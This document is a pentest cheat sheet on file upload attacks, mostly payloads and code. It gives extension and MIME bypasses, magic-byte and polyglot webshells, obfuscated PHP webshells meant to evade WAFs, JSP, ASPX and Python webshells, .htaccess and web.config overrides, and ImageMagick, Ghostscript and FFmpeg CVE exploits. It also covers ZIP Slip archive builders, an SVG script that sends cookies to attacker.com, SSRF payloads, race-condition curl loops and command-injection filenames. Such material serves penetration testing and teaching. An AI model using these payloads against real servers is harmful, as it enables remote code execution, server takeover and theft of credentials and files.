# File Upload Attacks

> File upload vulnerabilities occur when a web application allows users to upload files without properly validating the file type, content, or storage location. Exploiting these flaws can lead to remote code execution (RCE), cross-site scripting (XSS), denial of service (DoS), or complete server compromise. File upload is one of the most direct paths from unauthenticated user to full system control.

## Summary

* [Tools](#tools)
* [Extension Bypass](#extension-bypass)
    * [Double Extensions](#double-extensions)
    * [Null Byte Injection](#null-byte-injection)
    * [Case Variation](#case-variation)
    * [Trailing Characters](#trailing-characters)
    * [Semicolon Bypass](#semicolon-bypass)
    * [Alternative Executable Extensions](#alternative-executable-extensions)
* [Content-Type Bypass](#content-type-bypass)
* [Magic Bytes Injection](#magic-bytes-injection)
* [.htaccess Upload](#htaccess-upload)
* [Polyglot Files](#polyglot-files)
* [Webshell Uploads](#webshell-uploads)
    * [PHP Webshells](#php-webshells)
    * [JSP Webshells](#jsp-webshells)
    * [ASP/ASPX Webshells](#aspaspx-webshells)
    * [Python Webshells](#python-webshells)
* [Image Processing Exploitation](#image-processing-exploitation)
    * [ImageMagick](#imagemagick)
    * [Ghostscript](#ghostscript)
    * [FFmpeg](#ffmpeg)
* [SVG XSS via Upload](#svg-xss-via-upload)
* [ZIP Slip Attack](#zip-slip-attack)
* [File Upload to SSRF](#file-upload-to-ssrf)
* [Server-Specific Bypasses](#server-specific-bypasses)
    * [Apache](#apache)
    * [Nginx](#nginx)
    * [IIS](#iis)
    * [Tomcat](#tomcat)
* [Race Condition in Upload](#race-condition-in-upload)
* [Filename Injection](#filename-injection)
* [Labs](#labs)
* [References](#references)


## Tools

* [almandin/fuxploider](https://github.com/almandin/fuxploider) - File upload vulnerability scanner and exploitation tool
* [epinna/weevely3](https://github.com/epinna/weevely3) - Weaponized PHP web shell
* [AntSword](https://github.com/AntSwordProject/antSword) - Cross-platform webshell management toolkit
* [commixproject/commix](https://github.com/commixproject/commix) - Automated OS command injection exploitation (via uploaded files)
* [sensepost/reGeorg](https://github.com/sensepost/reGeorg) - Tunnel through webshell for pivoting
* [Hackvertor (Burp Extension)](https://portswigger.net/bappstore) - Useful for encoding/obfuscation during upload testing


## Extension Bypass

Many applications attempt to block dangerous file types by checking the file extension. These checks are often implemented poorly and can be bypassed.

### Double Extensions

Append an allowed extension after the executable one. Some servers parse the first recognized extension.

```
shell.php.jpg
shell.php.png
shell.php.gif
shell.php.pdf
shell.asp.jpg
shell.jsp.png
```

On Apache with `mod_mime`, if the last extension is not recognized, it walks backwards:

```
shell.php.blah     → Parsed as PHP (blah is unknown, falls back to php)
shell.php.xxx      → Parsed as PHP
```

### Null Byte Injection

Works on older PHP versions (< 5.3.4), Java, and some custom parsers:

```
shell.php%00.jpg
shell.php%00.png
shell.asp%00.jpg
shell.php\x00.jpg
```

URL-encoded variants:

```
shell.php%2500.jpg    (double-encoded null)
```

### Case Variation

Bypass case-sensitive extension blacklists:

```
shell.pHp
shell.PhP
shell.PHP
shell.Php5
shell.pHP7
shell.aSp
shell.jSp
shell.ASPX
```

### Trailing Characters

Add characters after the extension that some OS/servers strip:

```
shell.php.           (trailing dot - Windows strips it)
shell.php%20         (trailing space - Windows strips it)
shell.php%0a         (newline)
shell.php%0d%0a      (CRLF)
shell.php::$DATA     (Windows NTFS alternate data stream)
shell.php::$DATA.jpg
shell.php:jpg        (NTFS ADS shorthand)
shell.php/.          (path confusion)
```

### Semicolon Bypass

IIS 6 and some parsers treat semicolons as extension terminators:

```
shell.asp;.jpg       → IIS 6 executes as ASP
shell.asp;jpg
shell.php;.jpg
```

### Alternative Executable Extensions

When `.php` is blocked, try alternative extensions the server may still execute:

| Language | Alternative Extensions |
|----------|----------------------|
| PHP | `.php3`, `.php4`, `.php5`, `.php7`, `.pht`, `.phtml`, `.phar`, `.phps`, `.pgif`, `.shtml`, `.inc`, `.module` |
| ASP | `.asp`, `.aspx`, `.cer`, `.asa`, `.ashx`, `.asmx`, `.ascx`, `.cshtml`, `.vbhtml` |
| JSP | `.jsp`, `.jspx`, `.jsw`, `.jsv`, `.jspf`, `.wss`, `.do`, `.action` |
| Perl | `.pl`, `.pm`, `.cgi`, `.lib` |
| ColdFusion | `.cfm`, `.cfml`, `.cfc`, `.dbm` |
| Node.js | `.js`, `.mjs` (if server misconfigured) |
| Python | `.py`, `.wsgi` (if server misconfigured) |


## Content-Type Bypass

The `Content-Type` header in a multipart upload can be forged. Replace the actual type with an allowed MIME type:

```http
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg
```

```http
Content-Type: image/png
Content-Type: image/gif
Content-Type: image/svg+xml
Content-Type: application/pdf
Content-Type: application/octet-stream
Content-Type: text/plain
```

Some applications check `Content-Type` but not the actual file content, making this bypass trivial.


## Magic Bytes Injection

Prepend legitimate file magic bytes to a webshell to bypass content-based validation:

**GIF Header:**

```
GIF89a;
<?php system($_GET['cmd']); ?>
```

**PNG Header (hex):**

```python
payload = b'\x89PNG\r\n\x1a\n' + b'<?php system($_GET["cmd"]); ?>'
```

**JPEG Header (hex):**

```python
payload = b'\xff\xd8\xff\xe0' + b'<?php system($_GET["cmd"]); ?>'
```

**BMP Header:**

```python
payload = b'BM' + b'\x00' * 10 + b'<?php system($_GET["cmd"]); ?>'
```

**PDF Header:**

```
%PDF-1.5
<?php system($_GET['cmd']); ?>
```

Combine magic bytes with double extension for maximum bypass:

```
GIF89a;<?php system($_GET['cmd']); ?>
→ Save as: shell.gif.php  or  shell.php (with Content-Type: image/gif)
```


## .htaccess Upload

If `.htaccess` files can be uploaded, override Apache configuration to execute arbitrary extensions as PHP:

**Make .jpg files execute as PHP:**

```apache
AddType application/x-httpd-php .jpg
```

**Make all files in the directory execute as PHP:**

```apache
<FilesMatch ".*">
    SetHandler application/x-httpd-php
</FilesMatch>
```

**Execute a specific filename:**

```apache
<Files "shell.jpg">
    SetHandler application/x-httpd-php
</Files>
```

**Using php_value to get code execution via auto_prepend:**

```apache
php_value auto_prepend_file "shell.jpg"
```

Also consider uploading `.user.ini` for PHP-FPM:

```ini
auto_prepend_file=shell.jpg
```


## Polyglot Files

A polyglot file is valid as multiple file types simultaneously. Useful when both extension and content are validated.

**JPEG/PHP polyglot** using `exiftool`:

```bash
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
mv image.jpg image.php.jpg
```

**PNG/PHP polyglot:**

```bash
# Inject PHP into PNG IDAT chunk
python3 -c "
import struct, zlib
php = b'<?=\`\$_GET[c]\`?>'
# Create valid PNG with PHP in IDAT
data = b'IDAT' + zlib.compress(b'\x00' + php + b'\x00' * (8 - len(php) % 8))
chunk = struct.pack('>I', len(data)-4) + data + struct.pack('>I', zlib.crc32(data) & 0xffffffff)
with open('poly.png', 'wb') as f:
    f.write(b'\x89PNG\r\n\x1a\n')
    f.write(b'\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde')
    f.write(chunk)
    f.write(b'\x00\x00\x00\x00IEND\xaeB\x60\x82')
"
```

**GIF/PHP polyglot:**

```
GIF89a;
<?php
system($_GET['cmd']);
__halt_compiler();
```


## Webshell Uploads

### PHP Webshells

**Minimal:**

```php
<?php system($_GET['cmd']); ?>
```

**Obfuscated to bypass WAF/static analysis:**

```php
<?php $a='sy'.'st'.'em'; $a($_GET['c']); ?>
<?php $_="{"; $_=($_^"<").($_## ^">").($_^"/"); $__=$_("_"); $_=$__[1].$__[4].$__[10].$__[19].$__[14].$__[12]; $_($__[0]); ?>
<?php @eval($_POST['x']); ?>
<?php preg_replace('/.*/e', 'system("$_GET[c]")', ''); ?>
<?php echo `$_GET[c]`; ?>
<?php $f='assert'; $f($_POST['c']); ?>
```

**Short tags (when enabled):**

```php
<?=`$_GET[c]`?>
<? system($_GET['c']); ?>
```

### JSP Webshells

```jsp
<%@ page import="java.util.*,java.io.*"%>
<%
String cmd = request.getParameter("cmd");
Process p = Runtime.getRuntime().exec(cmd);
BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
String line;
while ((line = br.readLine()) != null) out.println(line);
%>
```

**JSP using ProcessBuilder:**

```jsp
<%
String cmd = request.getParameter("cmd");
ProcessBuilder pb = new ProcessBuilder("/bin/bash", "-c", cmd);
pb.redirectErrorStream(true);
Process p = pb.start();
java.util.Scanner s = new java.util.Scanner(p.getInputStream()).useDelimiter("\\A");
out.print(s.hasNext() ? s.next() : "");
%>
```

### ASP/ASPX Webshells

**Classic ASP:**

```asp
<%
Set oShell = CreateObject("WScript.Shell")
Set oExec = oShell.Exec("cmd /c " & Request("cmd"))
Response.Write oExec.StdOut.ReadAll()
%>
```

**ASPX:**

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
string cmd = Request["cmd"];
Process p = new Process();
p.StartInfo.FileName = "cmd.exe";
p.StartInfo.Arguments = "/c " + cmd;
p.StartInfo.RedirectStandardOutput = true;
p.StartInfo.UseShellExecute = false;
p.Start();
Response.Write(p.StandardOutput.ReadToEnd());
%>
```

### Python Webshells

If the server executes `.py` files (CGI, WSGI misconfiguration):

```python
#!/usr/bin/env python3
import subprocess, cgi
params = cgi.FieldStorage()
cmd = params.getvalue('cmd', 'id')
print("Content-Type: text/plain\n")
print(subprocess.check_output(cmd, shell=True).decode())
```


## Image Processing Exploitation

### ImageMagick

**CVE-2016-3714 (ImageTragick) — RCE via crafted SVG/MVG:**

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id")'
pop graphic-context
```

Save as `exploit.mvg` or `exploit.svg`.

**CVE-2022-44268 — Arbitrary file read via PNG:**

```bash
# Generate a PNG that reads /etc/passwd when processed
pngcrush -text a "profile" "/etc/passwd" input.png output.png
# Upload output.png → download the processed image → extract data
identify -verbose output_processed.png | grep -A 50 "Raw profile"
# Decode the hex to get file contents
python3 -c "print(bytes.fromhex('HEX_DATA_HERE').decode())"
```

**SSI via SVG (when ImageMagick processes SVGs):**

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="https://attacker.com/ssrf" />
  <image href="file:///etc/passwd" />
</svg>
```

### Ghostscript

**CVE-2023-36664 — RCE via crafted EPS/PDF:**

```postscript
%!PS
userdict /setpagedevice undef
save
legal
{ null restore } stopped { pop } if
{ legal } stopped { pop } if
restore
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
```

### FFmpeg

**SSRF via HLS playlist (CVE-2016-1897/1898):**

```m3u
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
concat:http://attacker.com/header.m3u|file:///etc/passwd
#EXT-X-ENDLIST
```

**FFmpeg SSRF via subtitle injection:**

```
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:,
http://attacker.com/?data=
```


## SVG XSS via Upload

SVG files are XML-based and can contain JavaScript. If served inline (not as `Content-Disposition: attachment`), they execute in the user's browser:

**Basic XSS:**

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)">
  <circle r="50"/>
</svg>
```

**Event handler XSS:**

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <rect width="100" height="100" onmouseover="alert(1)"/>
  <animate attributeName="onload" values="alert(1)"/>
  <set attributeName="onmouseover" to="alert(1)"/>
</svg>
```

**Embedded script:**

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script type="text/javascript">
    fetch('https://attacker.com/steal?cookie='+document.cookie)
  </script>
</svg>
```

**Using foreignObject for full HTML:**

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <foreignObject width="500" height="500">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <iframe src="javascript:alert(1)"></iframe>
    </body>
  </foreignObject>
</svg>
```


## ZIP Slip Attack

ZIP archives with path traversal in filenames can write files outside the intended extraction directory:

```python
import zipfile, io

z = zipfile.ZipFile('evil.zip', 'w')
z.writestr('../../../var/www/html/shell.php', '<?php system($_GET["cmd"]); ?>')
z.writestr('legit.txt', 'nothing to see here')
z.close()
```

**TAR variant:**

```python
import tarfile, io

t = tarfile.open('evil.tar.gz', 'w:gz')
info = tarfile.TarInfo(name='../../../var/www/html/shell.php')
data = b'<?php system($_GET["cmd"]); ?>'
info.size = len(data)
t.addfile(info, io.BytesIO(data))
t.close()
```

Targets: applications that accept ZIP/TAR uploads and extract them (document converters, plugin installers, theme uploaders).


## File Upload to SSRF

Upload files that cause the server to make outbound requests:

**Office documents with external references (OOXML):**

Edit `[Content_Types].xml` or document relationships in a `.docx`/`.xlsx`:

```xml
<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject"
  Target="http://attacker.com/ssrf" TargetMode="External"/>
```

**PDF with external actions:**

```
%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /URI /URI (http://attacker.com/ssrf) >> >>
endobj
```

**HTML file upload triggering server-side rendering:**

```html
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<iframe src="http://internal-service:8080/admin">
<link rel="stylesheet" href="http://attacker.com/ssrf">
```


## Server-Specific Bypasses

### Apache

* Double extensions: `shell.php.xxx` → php handler (mod_mime walks backwards)
* `.htaccess` upload to override parsing rules
* `mod_cgi` with uploaded `.cgi` or `.pl` scripts
* PATH_INFO: `/uploads/image.php/innocent.jpg` → PHP processes `image.php`

### Nginx

* `cgi.fix_pathinfo=1` (PHP default): `/uploads/avatar.jpg/x.php` → PHP processes `avatar.jpg`
* Misconfigured alias: `location /uploads { alias /var/www/uploads/; }` — trailing slash mismatch allows traversal
* Null byte (old versions): `shell.jpg%00.php`

### IIS

* Semicolon bypass (IIS 6): `shell.asp;.jpg`
* Short filename: `shell~1.asp` (8.3 convention)
* PUT method (WebDAV): `PUT /uploads/shell.asp` with `Content-Type: text/plain`
* NTFS streams: `shell.asp::$DATA`
* web.config upload to add handlers:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write">
      <add name="web_config" path="*.jpg" verb="*"
           modules="IsapiModule"
           scriptProcessor="%windir%\system32\inetsrv\asp.dll"
           resourceType="Unspecified" />
    </handlers>
  </system.webServer>
</configuration>
```

### Tomcat

* WAR file deployment via `/manager/text/deploy`
* JSP in disguise: rename `.jsp` → `.jspx` or `.jspf`
* `..;/` path traversal to reach upload handlers behind filters
* PUT method on WebDAV-enabled instances


## Race Condition in Upload

Some applications upload the file first, then validate and delete it. Exploit the time window:

**Concept:**

1. Upload `shell.php` rapidly
2. Simultaneously request `http://target.com/uploads/shell.php`
3. The file exists briefly between upload and deletion — race to execute it

**Using Burp Intruder or turbo-intruder:**

```python
# turbo-intruder script
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=20, requestsPerConnection=100)
    # Upload request
    upload_req = '''POST /upload HTTP/1.1\r\nHost: target.com\r\n...'''
    # Execute request
    exec_req = '''GET /uploads/shell.php?cmd=id HTTP/1.1\r\nHost: target.com\r\n...'''
    for i in range(1000):
        engine.queue(upload_req)
        engine.queue(exec_req)
```

**Using curl in parallel:**

```bash
# Terminal 1 - Continuous upload
while true; do curl -X POST -F "file=@shell.php" http://target.com/upload; done

# Terminal 2 - Continuous execution attempt
while true; do curl http://target.com/uploads/shell.php?cmd=id 2>/dev/null | grep -v "Not Found" && break; done
```


## Filename Injection

The uploaded filename itself may be used unsafely by the application:

**Command injection via filename:**

```
; id ;.php
$(whoami).php
`id`.php
| cat /etc/passwd #.php
```

**SQL injection via filename:**

```
' OR 1=1--.php
sleep(5)--.jpg
```

**XSS via filename (reflected in page):**

```
<img src=x onerror=alert(1)>.jpg
"><script>alert(1)</script>.jpg
```

**Path traversal via filename:**

```
../../../etc/cron.d/reverse-shell
..\..\..\..\inetpub\wwwroot\shell.aspx
```


## Labs

* [PortSwigger Web Security Academy - File Upload](https://portswigger.net/web-security/file-upload)
* [HackTheBox - File Upload challenges](https://www.hackthebox.com)
* [OWASP WebGoat - Unrestricted File Upload](https://owasp.org/www-project-webgoat/)
* [PentesterLab - File Upload exercises](https://pentesterlab.com)


## References

* [OWASP - Unrestricted File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
* [PayloadsAllTheThings - Upload Insecure Files](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
* [HackTricks - File Upload](https://book.hacktricks.wiki/en/pentesting-web/file-upload/index.html)
* [PortSwigger - File Upload Vulnerabilities](https://portswigger.net/web-security/file-upload)
* [ImageTragick](https://imagetragick.com/)
* [Insomnihack 2023 - ImageMagick CVE-2022-44268](https://www.synacktiv.com/publications/imagemagick-cve-2022-44268-arbitrary-file-read.html)
* [Zip Slip Vulnerability](https://snyk.io/research/zip-slip-vulnerability)
